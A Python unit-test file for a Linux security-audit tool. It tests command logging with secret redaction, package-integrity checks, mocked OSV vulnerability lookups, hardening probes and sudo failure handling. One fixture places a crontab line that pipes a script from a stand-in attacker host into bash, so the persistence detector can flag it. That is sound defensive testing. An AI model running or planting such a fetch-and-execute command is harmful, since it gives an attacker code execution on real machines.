"""Unit tests for the transparent Command Audit Log and Deep Scan mode."""

from __future__ import annotations

import json

from sentinux.ai.analyzer import preview_ai_payload
from sentinux.audit_service import export_report_markdown, load_report, run_full_audit
from sentinux.collectors.hardening import (
    parse_cpu_vulnerabilities,
    parse_fwupdmgr_updates,
    parse_rpi_eeprom_update,
    run_hardening_collectors,
)
from sentinux.collectors.hygiene import collect_hygiene_and_persistence_findings
from sentinux.collectors.packages import (
    _score_cvss3_vector,
    collect_package_audit,
    parse_installed_packages,
    parse_package_integrity_output,
    query_osv_vulnerabilities,
    resolve_osv_ecosystem,
)
from sentinux.executors.base import (
    CommandResult,
    RecordingExecutor,
    SudoAuthError,
    sanitize_logged_command,
    verify_sudo_access,
)
from sentinux.models import (
    AIConfig,
    AIProviderType,
    AuditOptions,
    DistroFamily,
    OSInfo,
    Severity,
    TargetConfig,
)
from tests.conftest import FakeExecutor


def test_recording_executor_tracks_statuses_phases_and_redacts_secrets():
    raw = FakeExecutor(
        files={"/etc/hostname": "mybox\n"},
        commands={
            "uname -r": CommandResult("uname -r", 0, "6.8.0-generic\n", ""),
            "ufw status": CommandResult("ufw status", 1, "", "ERROR: Vous devez être root pour pouvoir exécuter ce script"),
            "slow_cmd": CommandResult("slow_cmd", 124, "", "Timeout after 5s"),
            "bad_cmd": CommandResult("bad_cmd", 2, "", "invalid option"),
            "empty_cmd": CommandResult("empty_cmd", 0, "", ""),
        },
    )
    rec = RecordingExecutor(raw)

    with rec.phase("os_detect"):
        rec.run("uname -r")
        rec.read_file("/etc/hostname")
        rec.file_exists("/etc/nonexistent")

    with rec.phase("hardening"):
        rec.run("ufw status")
        rec.run("slow_cmd", timeout=5)
        rec.run("bad_cmd")
        rec.run("empty_cmd")
        rec.run("curl -H Authorization:secret123 password=mytopsecret https://example.test")
        assert rec.command_exists("missing_tool") is False

    rec.record_external_event(
        kind="api",
        command="POST https://api.osv.dev/v1/querybatch (batch 1/1, 40 pkgs)",
        duration_ms=85,
        status="ok",
        output_lines=3,
        note="3 CVE match(es)",
        phase="packages",
    )

    assert len(rec.entries) == 10
    assert rec.entries[0].phase == "os_detect"
    assert rec.entries[0].status == "ok"
    assert rec.entries[0].output_lines == 1
    assert rec.entries[1].kind == "read_file"
    assert rec.entries[1].status == "ok"
    assert rec.entries[2].kind == "file_exists"
    assert rec.entries[2].status == "empty"
    assert rec.entries[3].phase == "hardening"
    assert rec.entries[3].status == "denied"
    assert rec.entries[4].status == "timeout"
    assert rec.entries[5].status == "error"
    assert rec.entries[6].status == "empty"

    # Defensive secret redaction on command strings
    redacted_cmd = rec.entries[7].command
    assert "mytopsecret" not in redacted_cmd
    assert "secret123" not in redacted_cmd
    assert "[REDACTED]" in redacted_cmd

    # Missing optional binaries log cleanly as empty TEST entries rather than false errors
    assert rec.entries[8].kind == "command_exists"
    assert rec.entries[8].status == "empty"
    assert rec.entries[8].note == "not installed"

    assert rec.entries[9].kind == "api"
    assert rec.entries[9].phase == "packages"
    assert rec.entries[9].output_lines == 3

    assert "[REDACTED]" in sanitize_logged_command("export API_KEY=sk-live-abcdef123456")


def test_parse_package_integrity_output_debian_and_fedora():
    dpkg_out = (
        "??5?????? c /etc/ssh/sshd_config\n"
        "??5??????   /usr/bin/sudo\n"
        "??5??????   /usr/share/doc/demo/README\n"
        "........?   /usr/bin/ls\n"
    )
    crit, other = parse_package_integrity_output(dpkg_out, "apt")
    assert len(crit) == 1 and "/usr/bin/sudo" in crit[0]
    assert len(other) == 1 and "/usr/share/doc/demo/README" in other[0]

    rpm_out = (
        "S.5....T.  c /etc/httpd/conf/httpd.conf\n"
        "S.5......    /usr/lib64/libssl.so.3\n"
        ".......T.    /usr/bin/curl\n"
    )
    rcrit, rother = parse_package_integrity_output(rpm_out, "dnf")
    assert len(rcrit) == 1 and "/usr/lib64/libssl.so.3" in rcrit[0]
    assert rother == []


def test_query_osv_deep_scan_paginates_all_packages(monkeypatch):
    packages = {f"pkg-{i:03d}": "1.0.0-1" for i in range(250)}
    packages["openssl"] = "3.0.2-0ubuntu1"

    posted_batches: list[int] = []

    class FakeResponse:
        def __init__(self, count: int) -> None:
            self._count = count

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            results = [{"vulns": []} for _ in range(self._count)]
            if results:
                results[0] = {
                    "vulns": [
                        {
                            "id": f"CVE-2026-{len(posted_batches):04d}",
                            "summary": "Buffer overflow in package",
                            "database_specific": {"severity": "HIGH"},
                        }
                    ]
                }
            return {"results": results}

    class FakeClient:
        def __init__(self, *args, **kwargs) -> None:
            pass

        def __enter__(self):
            return self

        def __exit__(self, *args) -> None:
            return None

        def post(self, url: str, json: dict):
            assert "osv.dev" in url
            q = json["queries"]
            posted_batches.append(len(q))
            return FakeResponse(len(q))

    monkeypatch.setattr("sentinux.collectors.packages.httpx.Client", FakeClient)

    # Standard mode: only priority package(s), 1 batch
    std_stats: dict[str, int] = {}
    rec_std = RecordingExecutor(FakeExecutor())
    std_vulns, err = query_osv_vulnerabilities(
        packages,
        DistroFamily.UBUNTU,
        deep_scan=False,
        executor=rec_std,
        stats_out=std_stats,
    )
    assert err is None
    assert std_stats["packages_osv_checked"] == 1  # only openssl is in PRIORITY_PACKAGES
    assert posted_batches == [1]
    assert len(std_vulns) == 1

    # Deep scan mode: ALL 251 packages across 2 paginated batches (200 + 51)
    posted_batches.clear()
    deep_stats: dict[str, int] = {}
    rec_deep = RecordingExecutor(FakeExecutor())
    deep_vulns, err = query_osv_vulnerabilities(
        packages,
        DistroFamily.UBUNTU,
        deep_scan=True,
        batch_size=200,
        executor=rec_deep,
        stats_out=deep_stats,
    )
    assert err is None
    assert deep_stats["packages_osv_checked"] == 251
    assert posted_batches == [200, 51]
    assert len(deep_vulns) == 2
    api_entries = [e for e in rec_deep.entries if e.kind == "api"]
    assert len(api_entries) == 2
    assert "batch 1/2" in api_entries[0].command
    assert "batch 2/2" in api_entries[1].command


def test_deep_hardening_probes_cpu_firmware_world_writable_and_auditd():
    cpu_out = (
        "/sys/devices/system/cpu/vulnerabilities/meltdown:Not affected\n"
        "/sys/devices/system/cpu/vulnerabilities/spectre_v2:Mitigation: Enhanced IBRS\n"
        "/sys/devices/system/cpu/vulnerabilities/gather_data_sampling:Vulnerable: No microcode\n"
    )
    assert parse_cpu_vulnerabilities(cpu_out) == [("gather_data_sampling", "Vulnerable: No microcode")]

    fw_out = (
        "ThinkPad X280 System Firmware\n"
        "  Current version: 0.1.50\n"
        "  New version: 0.1.55\n"
    )
    assert len(parse_fwupdmgr_updates(fw_out)) == 1
    assert parse_fwupdmgr_updates("Devices with no available firmware updates: ...") == []

    ex = FakeExecutor(
        files={
            "/proc/sys/fs/suid_dumpable": "2\n",
        },
        commands={
            "/sys/devices/system/cpu/vulnerabilities": CommandResult("grep", 0, cpu_out, ""),
            "command -v fwupdmgr": CommandResult("command -v fwupdmgr", 0, "/usr/bin/fwupdmgr\n", ""),
            "fwupdmgr get-updates": CommandResult("fwupdmgr", 0, fw_out, ""),
            "find /etc /usr/local /opt /var/www": CommandResult("find", 0, "/etc/custom.conf\n", ""),
            "systemctl is-active auditd": CommandResult("systemctl", 3, "inactive\n", ""),
        },
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")

    std_ids = {f.id for f in run_hardening_collectors(ex, os_info, deep_scan=False)}
    assert "deep-cpu-hw-vulnerabilities" not in std_ids
    assert "deep-firmware-updates" not in std_ids
    assert "deep-world-writable-system" not in std_ids
    assert "deep-suid-dumpable" not in std_ids
    assert "deep-auditd-inactive" not in std_ids

    deep_ids = {f.id for f in run_hardening_collectors(ex, os_info, deep_scan=True)}
    assert "deep-cpu-hw-vulnerabilities" in deep_ids
    assert "deep-firmware-updates" in deep_ids
    assert "deep-world-writable-system" in deep_ids
    assert "deep-suid-dumpable" in deep_ids
    assert "deep-auditd-inactive" in deep_ids


def test_deep_hygiene_and_package_integrity_collectors():
    ex = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult("dpkg-query", 0, "sudo\t1.9.15\n", ""),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
            "dpkg --verify": CommandResult("dpkg --verify", 0, "??5??????   /usr/bin/sudo\n", ""),
            "-maxdepth 5": CommandResult("find", 0, "644 /home/alice/proj/server.key\n", ""),
            "-perm /6000": CommandResult("find", 0, "/opt/custom/python3\n", ""),
            "cat /etc/crontab": CommandResult("cat", 0, "0 * * * * root curl -s http://evil.test/x.sh | bash\n", ""),
        },
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")

    pkg_findings, _vulns, _notes = collect_package_audit(
        ex, os_info, include_cve_lookup=False, deep_scan=True
    )
    pkg_ids = {f.id for f in pkg_findings}
    assert "deep-pkg-integrity-modified" in pkg_ids
    integrity_f = next(f for f in pkg_findings if f.id == "deep-pkg-integrity-modified")
    assert integrity_f.severity == Severity.HIGH

    hyg_findings = collect_hygiene_and_persistence_findings(ex, os_info, deep_scan=True)
    hyg_ids = {f.id for f in hyg_findings}
    assert "hygiene-secret-file-perms" in hyg_ids
    assert "hygiene-dangerous-suid" in hyg_ids
    assert "hygiene-persistence-suspicious" in hyg_ids


def test_dpkg_verify_targets_core_and_priority_packages_to_avoid_timeout():
    recorded_cmds: list[str] = []

    class CapturingFake(FakeExecutor):
        def run(self, command: str, *, timeout: int = 30, use_sudo: bool = False) -> CommandResult:
            recorded_cmds.append(command)
            return super().run(command, timeout=timeout, use_sudo=use_sudo)

    ex = CapturingFake(
        commands={
            "${Priority}": CommandResult("prio", 0, "coreutils\nlibc6:amd64\nbash\n", ""),
            "dpkg-query -W": CommandResult("dpkg-query", 0, "coreutils\t9.4\nopenssl\t3.0.13\nfonts-noto\t1.0\n", ""),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
            "dpkg --verify": CommandResult("dpkg --verify", 0, "??5??????   /usr/bin/openssl\n", ""),
        }
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")
    findings, _vulns, _notes = collect_package_audit(ex, os_info, include_cve_lookup=False, deep_scan=True)
    assert any(f.id == "deep-pkg-integrity-modified" for f in findings)
    verify_cmd = next(c for c in recorded_cmds if c.startswith("dpkg --verify "))
    assert "coreutils" in verify_cmd
    assert "libc6:amd64" in verify_cmd
    assert "openssl" in verify_cmd
    assert "fonts-noto" not in verify_cmd


def test_full_audit_deep_scan_persists_command_log_and_excludes_from_ai_payload():
    ex = FakeExecutor(
        files={
            "/etc/os-release": 'ID=ubuntu\nPRETTY_NAME="Ubuntu 24.04"\n',
            "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\n",
            "/proc/sys/fs/suid_dumpable": "1\n",
        },
        commands={
            "for cmd in apt-get": CommandResult("tools", 0, "apt-get\nufw\nsudo\n", ""),
            "dpkg-query -W": CommandResult("dpkg-query", 0, "bash\t5.2\n", ""),
            "ufw status": CommandResult("ufw", 1, "", "Permission denied"),
        },
    )
    report = run_full_audit(
        TargetConfig(),
        AIConfig(provider=AIProviderType.NONE),
        AuditOptions(
            include_hardening=True,
            include_containers=False,
            include_hygiene=False,
            include_packages=True,
            include_cve_lookup=False,
            include_network=False,
            deep_scan=True,
            ask_ai=False,
            risk_acknowledged=True,
        ),
        executor=ex,
    )

    assert report.deep_scan is True
    assert report.scan_duration_seconds >= 0.0
    assert len(report.command_log) >= 10
    assert any(e.phase == "hardening" for e in report.command_log)
    assert any(e.phase == "packages" for e in report.command_log)
    assert report.metadata["deep_scan"] is True
    assert report.metadata["commands_total"] == len(report.command_log)
    assert report.metadata["packages_total"] == 1

    # Roundtrip persistence
    reloaded = load_report(report.report_id)
    assert reloaded.deep_scan is True
    assert len(reloaded.command_log) == len(report.command_log)
    assert reloaded.command_log[0].command == report.command_log[0].command

    # Markdown export includes mode & command log section
    md = export_report_markdown(reloaded)
    assert "Approfondi (Deep Scan)" in md
    assert "## Journal des commandes lancées" in md

    # AI payload NEVER includes raw command_log entries
    ai_preview = preview_ai_payload(reloaded, AIConfig(provider=AIProviderType.OPENAI))
    parsed_ai = json.loads(ai_preview.scrubbed_text)
    assert "command_log" not in parsed_ai
    assert "dpkg-query" not in ai_preview.scrubbed_text


def test_resolve_osv_ecosystem_and_dpkg_installed_only_parsing():
    assert (
        resolve_osv_ecosystem(
            DistroFamily.UBUNTU,
            OSInfo(distro_id="ubuntu", distro_name="Ubuntu 24.04.5 LTS", version="24.04", family=DistroFamily.UBUNTU),
        )
        == "Ubuntu:24.04:LTS"
    )
    assert (
        resolve_osv_ecosystem(
            DistroFamily.UBUNTU,
            OSInfo(distro_id="ubuntu", distro_name="Ubuntu 24.10", version="24.10", family=DistroFamily.UBUNTU),
        )
        == "Ubuntu:24.10"
    )
    assert (
        resolve_osv_ecosystem(
            DistroFamily.UBUNTU,
            OSInfo(distro_id="linuxmint", distro_name="Linux Mint 22", version="22", family=DistroFamily.UBUNTU),
        )
        == "Ubuntu"
    )
    assert (
        resolve_osv_ecosystem(
            DistroFamily.DEBIAN,
            OSInfo(distro_id="debian", distro_name="Debian GNU/Linux 13 (trixie)", version="13", family=DistroFamily.DEBIAN),
        )
        == "Debian:13"
    )
    assert (
        resolve_osv_ecosystem(
            DistroFamily.FEDORA,
            OSInfo(distro_id="fedora", distro_name="Fedora Linux 41", version="41", family=DistroFamily.FEDORA),
        )
        is None
    )
    assert (
        resolve_osv_ecosystem(
            DistroFamily.FEDORA,
            OSInfo(distro_id="rocky", distro_name="Rocky Linux 9", version="9", family=DistroFamily.FEDORA),
        )
        == "Rocky Linux"
    )

    # 3-column dpkg status format must skip removed `config-files` (`rc`) packages
    dpkg_out = (
        "installed\tcurl\t8.5.0-2ubuntu10.17\n"
        "config-files\tsamba\t2:4.19.5+dfsg-4ubuntu9\n"
        "installed\topenssl\t3.0.13-0ubuntu3.18\n"
        "deinstall\toldpkg\t1.0-1\n"
    )
    parsed = parse_installed_packages(dpkg_out)
    assert parsed == {"curl": "8.5.0-2ubuntu10.17", "openssl": "3.0.13-0ubuntu3.18"}
    assert "samba" not in parsed

    # Backwards-compatible 2-column format (RPM / legacy tests) still works
    assert parse_installed_packages("openssl\t3.2.2-1.fc41\n") == {"openssl": "3.2.2-1.fc41"}

    # CVSS v3 vector scoring
    assert (_score_cvss3_vector("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") or 0) >= 9.0
    assert 7.0 <= (_score_cvss3_vector("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H") or 0) < 9.0
    assert (_score_cvss3_vector("CVSS:3.1/AV:L/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N") or 10) < 4.0


def test_osv_enrichment_separates_fixable_and_unfixed_cves(monkeypatch):
    seen_ecosystems: list[str] = []

    detail_payloads: dict[str, dict] = {
        "UBUNTU-CVE-2026-8286": {
            "id": "UBUNTU-CVE-2026-8286",
            "details": "Curl heap vulnerability fixed in Ubuntu 24.04.",
            "severity": [{"type": "Ubuntu", "score": "high"}],
            "affected": [
                {
                    "package": {"name": "curl", "ecosystem": "Ubuntu:24.04:LTS"},
                    "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "8.5.0-2ubuntu10.18"}]}],
                }
            ],
        },
        "USN-9929-1": {
            "id": "USN-9929-1",
            "summary": "curl regression",
            "related": ["UBUNTU-CVE-2026-8286"],
            "affected": [
                {
                    "package": {"name": "curl", "ecosystem": "Ubuntu:24.04:LTS"},
                    "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "8.5.0-2ubuntu10.18"}]}],
                }
            ],
        },
        "UBUNTU-CVE-2026-107495": {
            "id": "UBUNTU-CVE-2026-107495",
            "details": "Issue summary: AAD CCM cipher edge case with no distro fix yet.",
            "severity": [{"type": "Ubuntu", "score": "medium"}],
            "affected": [
                {
                    "package": {"name": "openssl", "ecosystem": "Ubuntu:24.04:LTS"},
                    "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}]}],
                }
            ],
        },
        "UBUNTU-CVE-2026-40228": {
            "id": "UBUNTU-CVE-2026-40228",
            "details": "Minor ANSI escape issue in systemd-journald.",
            "severity": [{"type": "Ubuntu", "score": "low"}],
            "affected": [
                {
                    "package": {"name": "systemd", "ecosystem": "Ubuntu:24.04:LTS"},
                    "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}]}],
                }
            ],
        },
    }

    class FakeResp:
        def __init__(self, data: dict) -> None:
            self._data = data

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            return self._data

    class FakeOsvClient:
        def __init__(self, *args, **kwargs) -> None:
            pass

        def __enter__(self):
            return self

        def __exit__(self, *args) -> None:
            return None

        def post(self, url: str, json: dict):
            results = []
            for q in json["queries"]:
                seen_ecosystems.append(q["package"]["ecosystem"])
                name = q["package"]["name"]
                if name == "curl":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-8286"}, {"id": "USN-9929-1"}]})
                elif name == "openssl":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-107495"}]})
                elif name == "systemd":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-40228"}]})
                else:
                    results.append({"vulns": []})
            return FakeResp({"results": results})

        def get(self, url: str):
            vid = url.rsplit("/", 1)[-1]
            return FakeResp(detail_payloads[vid])

    monkeypatch.setattr("sentinux.collectors.packages.httpx.Client", FakeOsvClient)

    ex = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult(
                "dpkg-query",
                0,
                (
                    "installed\tcurl\t8.5.0-2ubuntu10.17\n"
                    "installed\topenssl\t3.0.13-0ubuntu3.18\n"
                    "installed\tsystemd\t255.4-1ubuntu8.19\n"
                    "config-files\tsamba\t2:4.19.5+dfsg-4ubuntu9\n"
                ),
                "",
            ),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
        }
    )
    os_info = OSInfo(
        distro_id="ubuntu",
        distro_name="Ubuntu 24.04.5 LTS",
        version="24.04",
        family=DistroFamily.UBUNTU,
        package_manager="apt",
    )
    stats: dict[str, int] = {}
    findings, vulns, notes = collect_package_audit(ex, os_info, include_cve_lookup=True, stats_out=stats)
    assert notes == []
    assert seen_ecosystems and all(e == "Ubuntu:24.04:LTS" for e in seen_ecosystems)
    assert stats["packages_total"] == 3  # removed samba excluded
    assert stats["cves_fixable"] == 2
    assert stats["cves_unfixed"] == 2

    by_id = {f.id: f for f in findings}
    assert "pkg-cve-matches" in by_id
    assert "pkg-cve-unfixed" in by_id

    # Actionable finding targets ONLY curl (which actually has fixed_version 8.5.0-2ubuntu10.18)
    fixable_f = by_id["pkg-cve-matches"]
    assert fixable_f.severity == Severity.HIGH
    assert fixable_f.remediation is not None
    cmd = fixable_f.remediation.commands[0]
    assert "curl" in cmd
    assert "openssl" not in cmd
    assert "systemd" not in cmd
    assert "samba" not in cmd

    # Unfixed finding (openssl + systemd already at latest official version) is INFO with NO bogus apt-get script
    unfixed_f = by_id["pkg-cve-unfixed"]
    assert unfixed_f.severity == Severity.INFO
    assert unfixed_f.remediation is None
    assert "openssl" in unfixed_f.summary and "systemd" in unfixed_f.summary

    # Enriched vulnerabilities preserve real severity, summary, fixed_version, and fix_available
    by_cve = {v.cve_id: v for v in vulns}
    assert by_cve["UBUNTU-CVE-2026-8286"].fixed_version == "8.5.0-2ubuntu10.18"
    assert by_cve["UBUNTU-CVE-2026-8286"].fix_available is True
    assert by_cve["USN-9929-1"].severity == Severity.HIGH  # inherited from related CVE
    assert by_cve["UBUNTU-CVE-2026-107495"].fix_available is False
    assert "AAD CCM cipher" in by_cve["UBUNTU-CVE-2026-107495"].summary
    assert by_cve["UBUNTU-CVE-2026-40228"].severity == Severity.LOW
    assert by_cve["UBUNTU-CVE-2026-40228"].fix_available is False


def test_arm_deep_hardening_avoids_x86_microcode_and_checks_rpi_eeprom():
    eeprom_pending = (
        "*** UPDATE AVAILABLE ***\n"
        "BOOTLOADER: update available\n"
        "   CURRENT: Thu  8 May 15:13:17 UTC 2025 (1746717197)\n"
        "    LATEST: Wed 12 Nov 14:22:10 UTC 2025 (1762957330)\n"
        "   RELEASE: default (/usr/lib/firmware/raspberrypi/bootloader-2712/default)\n"
    )
    assert parse_rpi_eeprom_update(eeprom_pending) is not None
    assert "May" in (parse_rpi_eeprom_update(eeprom_pending) or "")
    assert parse_rpi_eeprom_update("BOOTLOADER: up to date\n") is None

    ran_cmds: list[str] = []

    class CapturingFake(FakeExecutor):
        def run(self, command: str, *, timeout: int = 30, use_sudo: bool = False) -> CommandResult:
            ran_cmds.append(command)
            return super().run(command, timeout=timeout, use_sudo=use_sudo)

    ex = CapturingFake(
        commands={
            "/sys/devices/system/cpu/vulnerabilities": CommandResult(
                "grep", 0, "/sys/devices/system/cpu/vulnerabilities/spectre_v2:Vulnerable\n", ""
            ),
            "command -v rpi-eeprom-update": CommandResult("which", 0, "/usr/bin/rpi-eeprom-update\n", ""),
            "LC_ALL=C rpi-eeprom-update": CommandResult("rpi-eeprom-update", 0, eeprom_pending, ""),
        }
    )
    arm_os = OSInfo(
        distro_id="debian",
        distro_name="Debian GNU/Linux 13 (trixie)",
        version="13",
        family=DistroFamily.DEBIAN,
        arch="aarch64",
        package_manager="apt",
    )
    findings = run_hardening_collectors(ex, arm_os, deep_scan=True)
    by_id = {f.id: f for f in findings}

    assert "deep-cpu-hw-vulnerabilities" in by_id
    cpu_rem = by_id["deep-cpu-hw-vulnerabilities"].remediation
    assert cpu_rem is not None
    joined_cpu = " ".join(cpu_rem.commands)
    assert "intel-microcode" not in joined_cpu
    assert "amd64-microcode" not in joined_cpu
    assert "apt-get upgrade" in joined_cpu

    assert "deep-rpi-eeprom-updates" in by_id
    rpi_f = by_id["deep-rpi-eeprom-updates"]
    assert rpi_f.remediation is not None
    assert rpi_f.remediation.commands == ["rpi-eeprom-update -a"]
    # Audit probe itself must remain strictly read-only (never pass -a during audit)
    eeprom_probes = [c for c in ran_cmds if "rpi-eeprom-update" in c and "command -v" not in c]
    assert eeprom_probes and all(" -a" not in c for c in eeprom_probes)


def test_verify_sudo_access_fail_fast_aborts_audit_without_saving_bogus_report():
    import pytest

    from sentinux.audit_service import list_saved_reports

    ran_cmds: list[str] = []

    class TrackingFake(FakeExecutor):
        def run(self, command: str, *, timeout: int = 30, use_sudo: bool = False) -> CommandResult:
            ran_cmds.append(command)
            return super().run(command, timeout=timeout, use_sudo=use_sudo)

    # 1. Wrong sudo password (French sudo stderr) -> aborts immediately on `id -u`, zero collectors run, zero report saved
    before_count = len(list_saved_reports())
    ex_bad_pw = TrackingFake(
        commands={
            "id -u": CommandResult("id -u", 1, "", "Désolé, essayez de nouveau.\nsudo: 1 tentative de mot de passe incorrect"),
        }
    )
    with pytest.raises(SudoAuthError) as exc_info:
        run_full_audit(
            TargetConfig(use_sudo=True, sudo_password="wrong-password"),
            AIConfig(provider=AIProviderType.NONE),
            AuditOptions(ask_ai=False, risk_acknowledged=True),
            executor=ex_bad_pw,
        )
    assert "wrong-password" not in str(exc_info.value)
    assert ran_cmds == ["id -u"]  # Stopped on probe #1; never spammed 55 failing sudo commands
    assert len(list_saved_reports()) == before_count

    # 2. Missing sudo password (sudo -n without NOPASSWD) -> clear password-required error
    ex_no_pw = FakeExecutor(
        commands={"id -u": CommandResult("id -u", 1, "", "sudo: un mot de passe est nécessaire\n")}
    )
    with pytest.raises(SudoAuthError) as exc_req:
        verify_sudo_access(ex_no_pw, TargetConfig(use_sudo=True, sudo_password=None))
    assert "NOPASSWD" in str(exc_req.value)

    # 3. Missing sudo binary (rc=127) -> clear not-installed error
    ex_no_sudo = FakeExecutor(
        commands={"id -u": CommandResult("id -u", 127, "", "bash: sudo: command not found\n")}
    )
    with pytest.raises(SudoAuthError) as exc_bin:
        verify_sudo_access(ex_no_sudo, TargetConfig(use_sudo=True, sudo_password="pw"))
    assert "sudo" in str(exc_bin.value).lower()

    # 4. Valid sudo returning UID 0 (even after remote MOTD banner) succeeds cleanly
    ex_ok = FakeExecutor(commands={"id -u": CommandResult("id -u", 0, "Welcome to Ubuntu\n0\n", "")})
    verify_sudo_access(ex_ok, TargetConfig(use_sudo=True, sudo_password="valid"))

    # 5. use_sudo=False is a no-op
    verify_sudo_access(ex_bad_pw, TargetConfig(use_sudo=False))


def test_deep_scan_enriches_more_than_80_osv_advisories_without_false_fixables(monkeypatch):
    pkg_count = 120
    dpkg_lines = "\n".join(f"installed\tpkg-{i:03d}\t1.0.0-1ubuntu1" for i in range(pkg_count)) + "\n"
    fetched_ids: list[str] = []

    class FakeResp:
        def __init__(self, data: dict) -> None:
            self._data = data

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            return self._data

    class FakeOsvClient:
        def __init__(self, *args, **kwargs) -> None:
            pass

        def __enter__(self):
            return self

        def __exit__(self, *args) -> None:
            return None

        def post(self, url: str, json: dict):
            results = []
            for q in json["queries"]:
                name = q["package"]["name"]
                idx = name.split("-")[1]
                results.append({"vulns": [{"id": f"UBUNTU-CVE-2026-{idx}"}]})
            return FakeResp({"results": results})

        def get(self, url: str):
            vid = url.rsplit("/", 1)[-1]
            fetched_ids.append(vid)
            idx = vid.rsplit("-", 1)[-1]
            return FakeResp(
                {
                    "id": vid,
                    "details": f"Unfixed upstream tracking issue for pkg-{idx}.",
                    "severity": [{"type": "Ubuntu", "score": "low"}],
                    "affected": [
                        {
                            "package": {"name": f"pkg-{idx}", "ecosystem": "Ubuntu:24.04:LTS"},
                            "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}]}],
                        }
                    ],
                }
            )

    monkeypatch.setattr("sentinux.collectors.packages.httpx.Client", FakeOsvClient)

    ex = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult("dpkg-query", 0, dpkg_lines, ""),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
        }
    )
    os_info = OSInfo(
        distro_id="ubuntu",
        distro_name="Ubuntu 24.04.5 LTS",
        version="24.04",
        family=DistroFamily.UBUNTU,
        package_manager="apt",
    )
    stats: dict[str, int] = {}
    findings, vulns, notes = collect_package_audit(
        ex, os_info, include_cve_lookup=True, deep_scan=True, stats_out=stats
    )
    assert notes == []
    assert len(fetched_ids) == pkg_count  # Deep scan must enrich > 80 advisories
    assert len(vulns) == pkg_count
    assert all(v.fix_available is False for v in vulns)
    assert stats["cves_fixable"] == 0
    assert stats["cves_unfixed"] == pkg_count
    assert stats["cves_unenriched"] == 0

    by_id = {f.id: f for f in findings}
    assert "pkg-cve-matches" not in by_id
    assert "pkg-cve-unfixed" in by_id
    assert by_id["pkg-cve-unfixed"].severity == Severity.INFO
    assert by_id["pkg-cve-unfixed"].remediation is None


def test_unenriched_osv_overflow_never_flags_up_to_date_packages_as_fixable(monkeypatch):
    from sentinux.diff_engine import compute_audit_diff
    from sentinux.models import AuditReport

    class FakeResp:
        def __init__(self, data: dict) -> None:
            self._data = data

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            return self._data

    class PartialOsvClient:
        def __init__(self, *args, **kwargs) -> None:
            pass

        def __enter__(self):
            return self

        def __exit__(self, *args) -> None:
            return None

        def post(self, url: str, json: dict):
            results = []
            for q in json["queries"]:
                name = q["package"]["name"]
                if name == "curl":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-0001"}]})
                elif name == "hplip":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-0002"}]})
                elif name == "libssl3":
                    results.append({"vulns": [{"id": "UBUNTU-CVE-2026-0003"}]})
                else:
                    results.append({"vulns": []})
            return FakeResp({"results": results})

        def get(self, url: str):
            vid = url.rsplit("/", 1)[-1]
            if vid == "UBUNTU-CVE-2026-0001":
                return FakeResp(
                    {
                        "id": vid,
                        "details": "Confirmed unfixed curl issue.",
                        "severity": [{"type": "Ubuntu", "score": "low"}],
                        "affected": [
                            {
                                "package": {"name": "curl", "ecosystem": "Ubuntu:24.04:LTS"},
                                "ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}]}],
                            }
                        ],
                    }
                )
            # Simulate cap overflow / transient failure on the other two advisories
            raise RuntimeError("transient osv detail timeout")

    monkeypatch.setattr("sentinux.collectors.packages.httpx.Client", PartialOsvClient)

    os_info = OSInfo(
        distro_id="ubuntu",
        distro_name="Ubuntu 24.04.5 LTS",
        version="24.04",
        family=DistroFamily.UBUNTU,
        package_manager="apt",
    )

    # Case 1: apt list --upgradable is empty -> un-enriched hplip CVE (fix_available=None) MUST NOT trigger pkg-cve-matches
    ex_uptodate = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult(
                "dpkg-query",
                0,
                "installed\tcurl\t8.5.0-2ubuntu10.17\ninstalled\thplip\t3.23.12+dfsg0-0ubuntu5\n",
                "",
            ),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
        }
    )
    stats1: dict[str, int] = {}
    findings1, vulns1, _ = collect_package_audit(
        ex_uptodate, os_info, include_cve_lookup=True, deep_scan=True, stats_out=stats1
    )
    by_id1 = {f.id: f for f in findings1}
    assert "pkg-cve-matches" not in by_id1
    assert "pkg-cve-unfixed" in by_id1
    assert by_id1["pkg-cve-unfixed"].severity == Severity.INFO
    assert by_id1["pkg-cve-unfixed"].remediation is None
    assert "correctif non vérifié" in by_id1["pkg-cve-unfixed"].evidence
    assert stats1["cves_fixable"] == 0
    assert stats1["cves_unfixed"] == 2
    assert stats1["cves_unenriched"] == 1

    # Diff engine must also ignore unverified overflow CVEs when enrichment ran
    diff = compute_audit_diff(
        AuditReport(report_id="curr", security_score=95, risk_grade="A", vulnerabilities=vulns1),
        AuditReport(report_id="prev", security_score=95, risk_grade="A", vulnerabilities=[]),
    )
